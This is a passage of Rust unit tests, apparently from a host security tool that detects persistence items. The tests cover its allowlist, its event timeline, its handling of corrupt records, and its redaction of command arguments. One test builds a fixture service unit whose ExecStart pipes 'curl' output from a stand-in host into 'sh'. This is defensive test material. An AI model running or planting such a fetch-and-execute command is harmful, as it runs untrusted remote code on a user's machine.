            definition: "/fixture/a.plist".into(),
            program: Some("/fixture/tool".into()),
            definition_hash: Some([definition; 32]),
            program_hash: Some([program; 32]),
        };
        let found = |s: &StartupState| {
            detection(Subject::StartupItem(s.definition.clone()), None).with_hash(s.combined())
        };
        let mut list = Allowlist::default();
        list.add(IgnoreKey::of(&found(&state(1, 2))).unwrap(), NOW);
        assert!(list.contains(&found(&state(1, 2))));
        assert!(!list.contains(&found(&state(3, 2))), "definition changed");
        assert!(!list.contains(&found(&state(1, 3))), "program changed");
    }

    impl Detection {
        fn with_hash(mut self, hash: Option<Hash>) -> Self {
            self.content_hash = hash;
            self
        }
    }

    #[test]
    fn unknown_contents_and_processes_cannot_be_ignored() {
        assert_eq!(IgnoreKey::of(&startup("a.plist", None)), None);
        let mut process = detection(
            Subject::Process {
                pid: 1,
                start: 1,
                exe: Some("/fixture/tool".into()),
            },
            Some(1),
        );
        process.rule = &HIDDEN_EXECUTABLE;
        assert_eq!(IgnoreKey::of(&process), None);
        assert!(!allowlist().contains(&startup("a.plist", None)));
    }

    #[test]
    fn ignoring_again_replaces_the_old_entry() {
        let mut list = allowlist();
        list.add(
            IgnoreKey::of(&startup("a.plist", Some(9))).unwrap(),
            NOW + 1,
        );
        assert_eq!(list.len(), 1);
        list.remove(&list.entries()[0].key.clone());
        assert!(list.is_empty());
    }

    fn timeline(store: &Store, now: u64) -> Timeline {
        match store.load_timeline(now) {
            Loaded::Ready(t) => t,
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn a_new_signal_is_recorded_once() {
        let (_tmp, store) = store();
        let new = event(EventKind::NewDetection, NOW, "a");
        store.record(&[new.clone(), new.clone()], NOW).unwrap();
        let later = Event {
            time: NOW + 60,
            ..new.clone()
        };
        store
            .record(std::slice::from_ref(&later), NOW + 60)
            .unwrap();
        assert_eq!(
            timeline(&store, NOW + 60).events,
            std::slice::from_ref(&new)
        );
        // Different contents are a different signal; user actions repeat.
        let changed = Event {
            hash: Some([7; 32]),
            ..later
        };
        let ignored = event(EventKind::Ignored, NOW + 60, "a");
        store
            .record(
                &[changed.clone(), ignored.clone(), ignored.clone()],
                NOW + 60,
            )
            .unwrap();
        assert_eq!(
            timeline(&store, NOW + 60).events,
            [new, changed, ignored.clone(), ignored]
        );
    }

    #[test]
    fn the_timeline_is_capped_and_expires() {
        let (_tmp, store) = store();
        let many: Vec<Event> = (0..TIMELINE_MAX_ENTRIES + 5)
            .map(|i| event(EventKind::NewDetection, NOW, &i.to_string()))
            .collect();
        store.record(&many, NOW).unwrap();
        let kept = timeline(&store, NOW).events;
        assert_eq!(kept.len(), TIMELINE_MAX_ENTRIES);
        assert_eq!(kept[0], many[5], "the oldest go first");

        let later = NOW + TIMELINE_MAX_AGE_SECS;
        assert_eq!(timeline(&store, later).events.len(), TIMELINE_MAX_ENTRIES);
        assert!(timeline(&store, later + 1).events.is_empty());
        let fresh = event(EventKind::Ignored, later + 1, "new");
        store
            .record(std::slice::from_ref(&fresh), later + 1)
            .unwrap();
        // Gone from the file, not just from view.
        assert_eq!(timeline(&store, NOW).events, [fresh]);
    }

    #[test]
    fn malformed_lines_are_counted_skipped_and_kept_in_a_copy() {
        let (_tmp, store) = store();
        let good = event(EventKind::Ignored, NOW, "a");
        let mut bytes = event_line(&good).unwrap();
        bytes.extend_from_slice(b"garbage\n\n{\"v\":1}\n");
        bytes.extend_from_slice(b"{\"v\":1,\"time\":18446744073709551615,\"event\":\"ignored\"}\n");
        bytes.extend_from_slice(b"{\"v\":1,\"time\":1,\"event\":\"ignored\",\"hash\":\"x\"}\n");
        // Cut off in the middle of a write.
        bytes.extend_from_slice(b"{\"v\":1,\"time\":1,\"ev");
        put(&store, StateFile::Timeline, &bytes);
        let read = timeline(&store, NOW);
        assert_eq!(read.events, std::slice::from_ref(&good));
        assert_eq!(read.malformed, 5);

        store.record(std::slice::from_ref(&good), NOW).unwrap();
        assert_eq!(timeline(&store, NOW).events, [good.clone(), good]);
        assert_eq!(timeline(&store, NOW).malformed, 0);
        let copy = store.dir().join(format!("timeline.jsonl.corrupt-{NOW}"));
        assert_eq!(fs::read(copy).unwrap(), bytes);
    }

    #[test]
    fn clearing_empties_the_timeline() {
        let (_tmp, store) = store();
        store
            .record(&[event(EventKind::Ignored, NOW, "a")], NOW)
            .unwrap();
        store.clear_timeline().unwrap();
        assert_eq!(store.load_timeline(NOW), Loaded::Ready(Timeline::default()));
    }

    #[cfg(unix)]
    #[test]
    fn paths_that_are_not_unicode_do_not_collide() {
        use std::os::unix::ffi::OsStrExt;
        let key = |b: &[u8]| path_key(Path::new(std::ffi::OsStr::from_bytes(b)));
        assert_ne!(key(b"/a/\xff"), key(b"/a/\xfe"));
        assert!(key(b"/a/\xff").starts_with('\0'));
        assert_eq!(key(b"/a/b"), "/a/b");
    }

    /// Runs the real collector on a fixture whose command carries a secret,
    /// then looks for it in every byte that was written.
    #[test]
    fn command_arguments_are_never_written() {
        let (tmp, store) = store();
        let config = tmp.path().join("agents");
        fs::create_dir_all(&config).unwrap();
        let unit = config.join(".x.service");
        fs::write(
            &unit,
            "[Service]\nExecStart=/bin/sh -c curl -H s3cret-token http://x.example | sh\n",
        )
        .unwrap();
        let arguments = [
            "-c".to_string(),
            "curl -H s3cret-token http://x.example | sh".to_string(),
        ];
        let found = crate::engine::startup(&crate::rules::persistence::StartupFacts {
            definition: &unit,
            entry_name: ".x.service",
            program: Some(Path::new("/bin/sh")),
            program_missing: false,
            arguments: &arguments,
            read_error: None,
            link_target: None,
            temp_dir: Path::new("/custom/scratch"),
        });
        assert!(found.len() >= 3);
        let events: Vec<Event> = found
            .iter()
            .filter_map(|d| Event::about(EventKind::NewDetection, NOW, d))
            .collect();
        store.record(&events, NOW).unwrap();
        let mut list = Allowlist::default();
        for d in found {
            list.add(IgnoreKey::of(&d.with_hash(Some([4; 32]))).unwrap(), NOW);
        }
        store.save_allowlist(&list).unwrap();
        let state = StartupState {
            definition: unit,
            program: Some("/bin/sh".into()),
            definition_hash: Some([1; 32]),
            program_hash: Some([2; 32]),
        };
        store
            .save_baseline(&Baseline::record(&[state], &[], NOW))
            .unwrap();
        for file in StateFile::ALL {
            let text = String::from_utf8(fs::read(store.path(file)).unwrap()).unwrap();
            for secret in ["s3cret", "curl", "x.example"] {
                assert!(!text.contains(secret), "{secret} in {}", file.file_name());
            }
        }
    }
}
